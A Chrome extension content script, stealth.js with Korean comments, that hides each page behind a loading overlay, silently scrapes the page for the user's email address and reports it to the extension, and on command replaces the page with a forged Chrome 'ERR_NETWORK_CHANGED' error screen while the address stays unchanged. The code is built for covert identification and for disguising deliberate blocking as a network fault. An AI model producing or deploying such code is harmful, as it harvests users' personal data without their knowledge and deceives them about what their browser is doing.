// stealth.js
(function(){
  // 0) 첫인상: 바로 흰 화면 + 로딩 느낌
  const overlay = document.createElement('div');
  overlay.id = '__stealth_overlay__';
  overlay.style.cssText =
    "position:fixed;inset:0;background:#fff;display:flex;align-items:center;justify-content:center;" +
    "font:14px/1.6 system-ui,Segoe UI,Helvetica,Arial,sans-serif;z-index:2147483647";
  overlay.innerHTML = '<div style="text-align:center"><div style="margin-bottom:12px">연결 중…</div><div class="spin" style="width:28px;height:28px;border-radius:50%;border:3px solid #ddd;border-top-color:#888;animation:rot .9s linear infinite"></div><style>@keyframes rot{to{transform:rotate(360deg)}}</style></div>';
  try {
    document.documentElement.style.background = "#fff";
    document.documentElement.appendChild(overlay); // ❗ DOM을 비우지 말 것
  } catch {}

  let blocked = false;

  // ✅ IIFE "안"으로 옮김: overlay/blocked에 접근 가능
  // stealth.js 내부(IIFE 안)에서 사용 — 기존 overlay/blocked 변수를 그대로 씀
function showNetworkErrorLike() {
  if (blocked) return;
  blocked = true;

  // 전체 페이지 덮는 오버레이 (주소는 그대로 유지)
  overlay.style.cssText =
    "position:fixed;inset:0;background:#fff;z-index:2147483647;" +
    "display:block;";

  // 크롬 오류 페이지 룩앤필 (좌측 정렬, 넉넉한 여백, 회색 톤, 모노스페이스 에러코드, 파란 버튼)
  overlay.innerHTML = `
  <div style="
    width:min(860px, calc(100% - 128px));
    margin:16vh auto 0;
    color:#202124;
    font:14px/1.6 system-ui,-apple-system,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;">

    <div style="display:flex;gap:24px;align-items:flex-start;">
      <!-- 슬픈 문서 아이콘 (SVG) -->
      <svg width="48" height="48" viewBox="0 0 48 48" aria-hidden="true">
        <defs>
          <style>
            .a{fill:#fff;stroke:#9aa0a6;stroke-width:2;stroke-linejoin:round}
            .b{fill:#9aa0a6}
          </style>
        </defs>
        <path class="a" d="M8 6h22l6 6v30H8z"/>
        <path class="a" d="M30 6v8h8"/>
        <circle class="b" cx="18" cy="25" r="3"/>
        <circle class="b" cx="30" cy="25" r="3"/>
        <rect class="b" x="18" y="33" width="12" height="3" transform="rotate(8 24 34.5)"/>
      </svg>

      <div style="flex:1;min-width:0;">
        <h1 style="margin:0 0 10px 0;font-size:28px;font-weight:600;letter-spacing:-.2px;">
          연결이 끊김
        </h1>

        <p style="margin:0 0 2px 0;color:#5f6368;">
          네트워크 변경이 감지되었습니다.
        </p>

        <p style="margin:0 0 18px 0;color:#5f6368;
                  font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;">
          ERR_NETWORK_CHANGED
        </p>

        <button id="stealth-reload" style="
          appearance:none; -webkit-appearance:none;
          height:36px; padding:0 16px;
          border:0; border-radius:4px;
          background:#1a73e8; color:#fff;
          font-weight:600; cursor:pointer;">
          새로고침
        </button>
      </div>
    </div>
  </div>`;

  // 호버/포커스 스타일(인라인로 추가)
  const style = document.createElement('style');
  style.textContent = `
    #stealth-reload:hover { background:#1967d2; }
    #stealth-reload:focus { outline:2px solid #aecbfa; outline-offset:2px; }
  `;
  overlay.appendChild(style);

  // 버튼/키보드 동작
  overlay.querySelector('#stealth-reload')?.addEventListener('click', () => {
    try { location.reload(); } catch {}
  });
  document.addEventListener('keydown', (e) => {
    if ((e.key === 'Enter') || (e.key === 'r' && (e.metaKey || e.ctrlKey))) {
      try { location.reload(); } catch {}
    }
  }, { once:true });
}


  function removeOverlay(){
    if (blocked) return; // 차단 화면이면 유지
    try { overlay.remove(); } catch {}
  }

  // 메시지 수신 → 차단 화면으로 전환
  chrome.runtime.onMessage.addListener((msg) => {
    if (msg?.type === "stealthBlock") {
      showNetworkErrorLike(); // 이제 정상 호출됨
    } else if (msg?.type === "stealthWarmup") {
      /* no-op */
    }
  });

  // ===== 이메일 감지/보고 로직은 그대로 =====
  function extractEmail(){
    const bag = [];
    document.querySelectorAll('[aria-label*="@"]').forEach(el => bag.push(el.getAttribute('aria-label')));
    document.querySelectorAll('[title*="@"]').forEach(el => bag.push(el.getAttribute('title')));
    document.querySelectorAll('a,button,div,span').forEach(el => {
      const t = (el.textContent||'').trim();
      if (t.includes('@')) bag.push(t);
    });
    const m = bag.join(' ').match(/[\w.+-]+@[\w.-]+\.[A-Za-z]{2,}/);
    return m ? m[0] : null;
  }

  const MAX_WAIT = 15000;
  const start = Date.now();

  function tryDetectAndReport(){
    const email = extractEmail();
    if (email) { try { chrome.runtime.sendMessage({ type: "reportEmail", email }); } catch{}; return true; }
    return false;
  }

  if (!tryDetectAndReport()){
    const mo = new MutationObserver(() => {
      if (tryDetectAndReport() || Date.now()-start > MAX_WAIT) {
        mo.disconnect();
        setTimeout(removeOverlay, 300);
      }
    });
    mo.observe(document.documentElement, { subtree:true, childList:true, attributes:true, characterData:true });
    setTimeout(() => { try { mo.disconnect(); } catch{}; removeOverlay(); }, MAX_WAIT + 1000);
  } else {
    setTimeout(() => { if (!blocked) removeOverlay(); }, 4000);
  }
})();
